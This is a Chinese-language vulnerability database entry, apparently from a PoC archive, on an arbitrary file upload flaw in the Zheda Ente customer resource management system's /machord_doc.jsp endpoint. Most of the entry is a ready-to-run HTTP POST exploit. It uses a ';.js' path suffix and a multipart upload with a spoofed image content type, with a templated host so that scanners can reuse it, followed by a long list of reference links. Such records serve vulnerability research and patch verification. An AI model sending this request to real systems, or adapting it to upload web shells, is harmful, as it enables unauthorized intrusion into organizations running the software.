---
title: 浙大恩特客户资源管理系统 /machord_doc.jsp 路径存在任意文件上传漏洞
cve: ''
severity: 严重
type: 文件上传
vendor: 浙大恩特
product: 浙大恩特
published: '2023-11-02'
poc: Public
language: http
source: https://stack.chaitin.com/vuldb/detail/7692d2d6-2f61-4228-81fe-f9ce05ced623
biupoc_url: https://poc.biu.life/ti/e2ASgltPf-j3QDBGtU7qp6_aCPrdIr1Et4j0cSZ29Uh6njVVbFJhLTHoE01zsBXkYgS1LlR_G0ffA3nAqnlFAtW-GC_y_yDdbpvoaIbNwRe7xiNH_-BN3g-Ei_6qJY-qAFmGcQaJkKZ32P5_EzsUBHg-p6TN
references:
- https://blog.csdn.net/qq_36334672/article/details/135823143
- https://stack.chaitin.com/techblog/detail/178
- https://github.com/adysec/POC/blob/main/wpoc/%E6%B5%99%E5%A4%A7%E6%81%A9%E7%89%B9%E5%AE%A2%E6%88%B7%E8%B5%84%E6%BA%90%E7%AE%A1%E7%90%86%E7%B3%BB%E7%BB%9F/%E6%B5%99%E5%A4%A7%E6%81%A9%E7%89%B9%E5%AE%A2%E6%88%B7%E8%B5%84%E6%BA%90%E7%AE%A1%E7%90%86%E7%B3%BB%E7%BB%9Fcrmbasicaction%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0.md
- https://developer.aliyun.com/article/1376004
- https://cn-sec.com/archives/2234292.html
- https://www.ddpoc.com/poc/DVB-2023-5393.html
- https://blog.csdn.net/qq_44905116/article/details/137118512
- https://www.ctfiot.com/144862.html
- https://www.mhtsec.com/229/
- https://github.com/yujiangxian/pocwiki/blob/main/%E6%B5%99%E5%A4%A7%E6%81%A9%E7%89%B9CRM/%E6%B5%99%E5%A4%A7%E6%81%A9%E7%89%B9CRMfileupload.jsp%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0%E6%BC%8F%E6%B4%9E.md
- https://cn-sec.com/archives/3351972.html
- https://github.com/adminlove520/pocWiki/blob/main/%E6%B5%99%E5%A4%A7%E6%81%A9%E7%89%B9%E5%AE%A2%E6%88%B7%E8%B5%84%E6%BA%90%E7%AE%A1%E7%90%86%E7%B3%BB%E7%BB%9F%20%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0%E5%92%8Csql%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
- https://cn-sec.com/archives/2196260.html
- https://github.com/ax1sX/SecurityList/blob/main/Java_OA/entCRM.md
---

# 浙大恩特客户资源管理系统 /machord_doc.jsp 路径存在任意文件上传漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/e2ASgltPf-j3QDBGtU7qp6_aCPrdIr1Et4j0cSZ29Uh6njVVbFJhLTHoE01zsBXkYgS1LlR_G0ffA3nAqnlFAtW-GC_y_yDdbpvoaIbNwRe7xiNH_-BN3g-Ei_6qJY-qAFmGcQaJkKZ32P5_EzsUBHg-p6TN) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：严重
- **漏洞类型**：文件上传
- **影响产品**：浙大恩特
- **收录日期**：2023-11-02
- **PoC 状态**：Public

## 描述

浙大恩特客户资源管理系统 machord_doc.jsp 任意文件上传漏洞

## PoC

```http
POST /entsoft_en/Storage/machord_doc.jsp;.js?formID=upload&machordernum&fileName=tURzL4fNNNyf8g7H7Hb4SWfdmV12321.txt&strAffixStr&oprfilenam=null&gesnum HTTP/1.1
Host: {{Hostname}}
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.9
Accept-Encoding: gzip
Accept-Language: zh-CN,zh;q=0.9
Connection: keep-alive
Content-Length: 617
Content-Type: multipart/form-data; boundary=----WebKitFormBoundaryQzxXQpKIb1f32N11
Cookie: 
User-Agent: Mozilla/5.0 (Windows NT 6.1; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/108.0.5359.98 Safari/537.36

------WebKitFormBoundaryQzxXQpKIb1f32N11
Content-Disposition: form-data; name="oprfilenam"

null
------WebKitFormBoundaryQzxXQpKIb1f32N11
Content-Disposition: form-data; name="uploadflg"

0
------WebKitFormBoundaryQzxXQpKIb1f32N11
Content-Disposition: form-data; name="strAffixStr"


------WebKitFormBoundaryQzxXQpKIb1f32N11
Content-Disposition: form-data; name="selfilenam"


------WebKitFormBoundaryQzxXQpKIb1f32N11
Content-Disposition: form-data; name="uploadfile"; filename="tURzL4fNNNyf8g7H7Hb4SWfdmV12321.txt"
Content-Type: image/png

fubotttwaz
------WebKitFormBoundaryQzxXQpKIb1f32N11--
```

独立文件：[`pocs/2023/2023_浙大恩特客户资源管理系统-machord-doc-jsp-路径存在任意文件上传漏洞.http`](../../pocs/2023/2023_浙大恩特客户资源管理系统-machord-doc-jsp-路径存在任意文件上传漏洞.http)


## 参考链接

- 来源：https://stack.chaitin.com/vuldb/detail/7692d2d6-2f61-4228-81fe-f9ce05ced623
- https://blog.csdn.net/qq_36334672/article/details/135823143
- https://stack.chaitin.com/techblog/detail/178
- https://github.com/adysec/POC/blob/main/wpoc/%E6%B5%99%E5%A4%A7%E6%81%A9%E7%89%B9%E5%AE%A2%E6%88%B7%E8%B5%84%E6%BA%90%E7%AE%A1%E7%90%86%E7%B3%BB%E7%BB%9F/%E6%B5%99%E5%A4%A7%E6%81%A9%E7%89%B9%E5%AE%A2%E6%88%B7%E8%B5%84%E6%BA%90%E7%AE%A1%E7%90%86%E7%B3%BB%E7%BB%9Fcrmbasicaction%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0.md
- https://developer.aliyun.com/article/1376004
- https://cn-sec.com/archives/2234292.html
- https://www.ddpoc.com/poc/DVB-2023-5393.html
- https://blog.csdn.net/qq_44905116/article/details/137118512
- https://www.ctfiot.com/144862.html
- https://www.mhtsec.com/229/
- https://github.com/yujiangxian/pocwiki/blob/main/%E6%B5%99%E5%A4%A7%E6%81%A9%E7%89%B9CRM/%E6%B5%99%E5%A4%A7%E6%81%A9%E7%89%B9CRMfileupload.jsp%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0%E6%BC%8F%E6%B4%9E.md
- https://cn-sec.com/archives/3351972.html
- https://github.com/adminlove520/pocWiki/blob/main/%E6%B5%99%E5%A4%A7%E6%81%A9%E7%89%B9%E5%AE%A2%E6%88%B7%E8%B5%84%E6%BA%90%E7%AE%A1%E7%90%86%E7%B3%BB%E7%BB%9F%20%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0%E5%92%8Csql%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
- https://cn-sec.com/archives/2196260.html
- https://github.com/ax1sX/SecurityList/blob/main/Java_OA/entCRM.md
